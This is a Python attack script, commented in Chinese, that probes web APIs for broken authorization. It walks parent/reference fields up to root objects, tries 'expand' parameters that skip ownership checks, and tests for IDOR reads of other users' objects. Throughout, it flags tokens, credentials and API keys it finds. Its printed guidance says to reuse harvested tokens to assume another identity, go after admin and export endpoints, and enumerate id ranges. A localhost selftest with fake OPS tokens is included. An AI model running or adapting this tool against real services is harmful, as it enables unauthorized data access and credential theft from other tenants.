#!/usr/bin/env python3
"""refwalk.py —— 资源引用图遍历 + 能力引用越权（"顺着 ref 爬到 root"）

【触发条件（只看观察到的形状）】
  · JSON 资源里带 `parent_ref`/`parent`/`directoryId`/`ref`/`owner_ref` 之类字段，
    值可能是 id，也可能是**另一个资源的 URL**；
  · 有个 `resolve`/`lookup`/`expand*` 接口：给它一个引用就返回完整对象；
  · 列表接口只回 id/名称，但详情接口对"别人的 id"也给全量（授权只校验了"登录"）。

【核心判据】
  1. **授权不一致**比"猜 id"值钱：同一对象经两个入口（get vs lookup、detail vs export）
     返回不同授权结果时，取宽松的那个；不要因为 get 回 403 就断定对象不可读。
  2. **引用即能力**：`expand=directory/members/owner` 这类参数常常绕过归属检查，
     把 root/admin 对象带出来；逐个枚举 expansion 名并 diff 响应。
  3. **敏感字段优先**：token/credential/secret/bootstrap/ops*/apiKey 出现即记录，
     哪怕它是嵌套在引用对象里（根对象 3 层以上是常态）。
  4. 遍历要有界：访问过的 id/URL 去重、深度上限、单 host 只走同源（避免打到外网）。

用法:
  refwalk.py walk --url 'http://h/api/node?id={ID}' --start 1 \
      [--ref-fields parent_ref,parent,directoryId] [--max-depth 8]
  refwalk.py expand --url 'http://h/api/node?id=1&expand={V}' \
      --values 'directory,members,owner,acl'
  refwalk.py lookup --url 'http://h/api/lookup?id={ID}' --own-id 1 --ids 2,3,4 [--sensitive]
  refwalk.py --selftest
退出码: 0 找到敏感记录/越权 / 3 未找到（打印图规模与已试 expansion）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

REF_KEYS = ("parent_ref", "parentRef", "parent", "ref", "directoryId", "directory_id",
            "owner_ref", "ownerRef", "node_ref", "root_ref")
SENSITIVE = re.compile(r"(token|credential|secret|password|passwd|bootstrap|api[_-]?key|"
                       r"ops[A-Z_]|private[_-]?key|access[_-]?key)", re.I)


def http(url: str, headers: dict, timeout: int = 15) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={"User-Agent": "refwalk/1", **headers})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


def parse_json(body: bytes):
    try:
        return json.loads(body.decode("utf-8", "replace"))
    except Exception:  # noqa: BLE001
        return None


def flatten(node, prefix=""):
    """把嵌套 JSON 摊平成 (path, value)，便于找敏感字段与引用。"""
    if isinstance(node, dict):
        for k, v in node.items():
            p = f"{prefix}.{k}" if prefix else k
            yield from flatten(v, p)
    elif isinstance(node, list):
        for i, v in enumerate(node):
            yield from flatten(v, f"{prefix}[{i}]")
    else:
        yield prefix, node


def sensitive_hits(obj) -> list[tuple[str, str]]:
    out = []
    for path, val in flatten(obj):
        if isinstance(val, (dict, list)):
            continue
        if SENSITIVE.search(path) or (isinstance(val, str) and SENSITIVE.search(val[:40])
                                      and len(str(val)) < 400):
            out.append((path, str(val)[:200]))
    return out


def find_refs(obj, fields: list[str]) -> list[str]:
    refs = []
    for path, val in flatten(obj):
        leaf = path.rsplit(".", 1)[-1].split("[")[0]
        if leaf in fields and isinstance(val, (str, int)):
            refs.append(str(val))
    return refs


def fetch_obj(tmpl: str, ident: str, headers: dict) -> tuple[int, bytes, object]:
    url = tmpl.replace("{ID}", urllib.parse.quote(str(ident), safe=""))
    st, body = http(url, headers)
    return st, body, parse_json(body)


def cmd_walk(a) -> int:
    headers = _headers(a.header)
    fields = [x.strip() for x in (a.ref_fields or ",".join(REF_KEYS)).split(",") if x.strip()]
    seen, queue = set(), [(str(a.start), 0)]
    nodes, best = 0, None
    while queue and nodes < a.max_nodes:
        ident, depth = queue.pop(0)
        if ident in seen or depth > a.max_depth:
            continue
        seen.add(ident)
        st, body, obj = fetch_obj(a.url, ident, headers)
        nodes += 1
        print(f"[{depth}] id={ident:<24} {st} {len(body):>7}B"
              + (f" keys={list(obj)[:6]}" if isinstance(obj, dict) else ""))
        if st != 200 or obj is None:
            continue
        hits = sensitive_hits(obj)
        for path, val in hits:
            print(f"     [sensitive] {path} = {val[:80]}")
        if hits and (best is None or len(hits) > len(best[1])):
            best = (ident, hits, obj)
        for ref in find_refs(obj, fields):
            if ref not in seen:
                # 引用是 URL 时只保留同源
                if ref.startswith("http"):
                    if urllib.parse.urlsplit(ref).netloc == urllib.parse.urlsplit(a.url).netloc:
                        # 把 URL 转成 tmpl 可查询的形式：直接用该 URL
                        queue.append((ref, depth + 1))
                else:
                    queue.append((ref, depth + 1))
    if best:
        ident, hits, obj = best
        print(f"\n[HIT] 引用链到 {ident}，敏感字段 {len(hits)} 个：")
        for p, v in hits[:6]:
            print(f"  {p} = {v[:120]}")
        print("\n[next] 用该 token/credential 换身份后重放业务流程；"
              "若它是 OPS/ADMIN 凭证，优先看后台接口与导出面。")
        return 0
    print(f"\n[miss] 遍历 {nodes} 个节点未发现敏感字段。下一步：\n"
          "  · 确认 --ref-fields 覆盖了该 API 的字段名（看原始 JSON 的 *_ref/*Id）；\n"
          "  · 引用可能是需要另行 resolve 的 id（先 GET /api/resolve?id=）；\n"
          "  · 试 expand 模式拿 owner/directory 的完整对象。")
    return 3


def cmd_expand(a) -> int:
    headers = _headers(a.header)
    if "{V}" not in a.url:
        print("[!] --url 需含 {V} 占位（如 ...&expand={V}）")
        return 1
    base_url = a.url.replace("{V}", "")
    st0, b0 = http(base_url, headers)
    print(f"[base] expand= （空）→ {st0} {len(b0)}B")
    hits = []
    for v in [x.strip() for x in a.values.split(",") if x.strip()]:
        st, body = http(a.url.replace("{V}", urllib.parse.quote(v)), headers)
        obj = parse_json(body)
        new_keys = ""
        if isinstance(obj, dict):
            new_keys = ",".join(list(obj)[:8])
        diff = body != b0
        sens = sensitive_hits(obj) if obj is not None else []
        print(f"  [{'DIFF' if diff else 'same'}] expand={v:<14} {st} {len(body):>7}B"
              + (f" keys={new_keys}" if new_keys else "")
              + (f" sensitive={[p for p, _ in sens][:3]}" if sens else ""))
        if diff and st == 200 and (sens or a.any_diff):
            hits.append((v, body, sens))
    if hits:
        v, body, sens = hits[0]
        print(f"\n[HIT] expand={v} 返回了额外数据（{len(body)}B）")
        for p, val in sens[:6]:
            print(f"  {p} = {val[:100]}")
        return 0
    print("\n[miss] 没有 expansion 返回额外数据。下一步：换名字（directory/members/"
          "owner/acl/children/ancestors/permissions/roles），或看列表接口是否支持 include=。")
    return 3


def cmd_lookup(a) -> int:
    headers = _headers(a.header)
    ids = [x.strip() for x in a.ids.split(",") if x.strip()]
    own = None
    if a.own_id:
        st, body, obj = fetch_obj(a.url, a.own_id, headers)
        print(f"[own] id={a.own_id} → {st} {len(body)}B")
        own = body
    rows = []
    for ident in ids:
        st, body, obj = fetch_obj(a.url, ident, headers)
        sens = sensitive_hits(obj) if obj is not None else []
        leaked = st == 200 and body != own and body
        print(f"  [{'LEAK' if leaked and sens else ('read' if leaked else 'deny')}] "
              f"id={ident:<10} {st} {len(body):>7}B sensitive={len(sens)}")
        if leaked and obj is not None and (sens or a.sensitive):
            rows.append((ident, sens, body))
    if rows:
        ident, sens, body = rows[0]
        print(f"\n[HIT] 对非本人 id 返回完整对象：{ident}")
        for p, v in sens[:6]:
            print(f"  {p} = {v[:100]}")
        print("\n[next] 这是授权不一致（IDOR）。批量枚举 id 区间前，先用 --probe-url 的"
              "只读端点分类 401/404 语义（401=存在非我），再扫。")
        return 0
    print("\n[miss] 未出现越权读。可能：id 是 UUID（不可枚举）、列表接口已过滤、"
          "或需要先 expand 拿引用。")
    return 3


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    graph = {
        "1": {"id": 1, "name": "leaf", "parent_ref": "2"},
        "2": {"id": 2, "name": "team", "parent_ref": "3"},
        "3": {"id": 3, "name": "provisioning-root",
              "bootstrap_credential": "OPS-TOKEN-abc123"},
        "4": {"id": 4, "name": "other-tenant", "opsToken": "OPS-OTHER-777"},
    }

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            sp = urllib.parse.urlsplit(self.path)
            q = dict(urllib.parse.parse_qsl(sp.query))
            ident = q.get("id", "")
            if sp.path == "/api/node":
                obj = graph.get(ident)
                if not obj:
                    return self._send(404, b'{"error":"not found"}')
                if q.get("expand") == "members":
                    obj = dict(obj, members=[graph["4"]])
                return self._send(200, json.dumps(obj).encode())
            if sp.path == "/api/lookup":
                obj = graph.get(ident)
                return self._send(200, json.dumps(obj).encode()) if obj else \
                    self._send(404, b"{}")
            if sp.path == "/api/get":
                # 只允许读自己的 id=1
                if ident != "1":
                    return self._send(403, b"forbidden")
                return self._send(200, json.dumps(graph["1"]).encode())
            self._send(404, b"{}")

        def _send(self, st, body):
            self.send_response(st)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        class A:
            url = f"{base}/api/node?id={{ID}}"
            start = "1"
            ref_fields = "parent_ref,parent"
            max_depth = 8
            max_nodes = 20
            header = []
        chk("walk 爬到 root 并发现 credential", cmd_walk(A()) == 0)

        class E:
            url = f"{base}/api/node?id=1&expand={{V}}"
            values = "name,directory,members"
            header = []
            any_diff = False
        chk("expand 发现 members 额外数据", cmd_expand(E()) == 0)

        class L:
            url = f"{base}/api/lookup?id={{ID}}"
            own_id = "1"
            ids = "2,3,4"
            header = []
            sensitive = True
        chk("lookup 发现越权对象", cmd_lookup(L()) == 0)

        class L2(L):
            pass
        l2 = L2()
        l2.url = f"{base}/api/get?id={{ID}}"
        l2.ids = "2,3"
        chk("授权一致的端点不误报", cmd_lookup(l2) == 3)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _headers(items) -> dict:
    h = {}
    for x in items or []:
        if ":" in x:
            k, v = x.split(":", 1)
            h[k.strip()] = v.strip()
    return h


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="资源引用图遍历 / 能力引用越权")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("walk")
    p.add_argument("--url", required=True, help="含 {ID} 的详情端点")
    p.add_argument("--start", required=True)
    p.add_argument("--ref-fields", default="")
    p.add_argument("--max-depth", type=int, default=8)
    p.add_argument("--max-nodes", type=int, default=40)
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_walk)
    p = sub.add_parser("expand")
    p.add_argument("--url", required=True, help="含 {V} 的 URL")
    p.add_argument("--values", default="directory,members,owner,acl,children,permissions")
    p.add_argument("--any-diff", action="store_true")
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_expand)
    p = sub.add_parser("lookup")
    p.add_argument("--url", required=True, help="含 {ID} 的端点")
    p.add_argument("--own-id", default="")
    p.add_argument("--ids", required=True)
    p.add_argument("--sensitive", action="store_true", default=True)
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_lookup)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
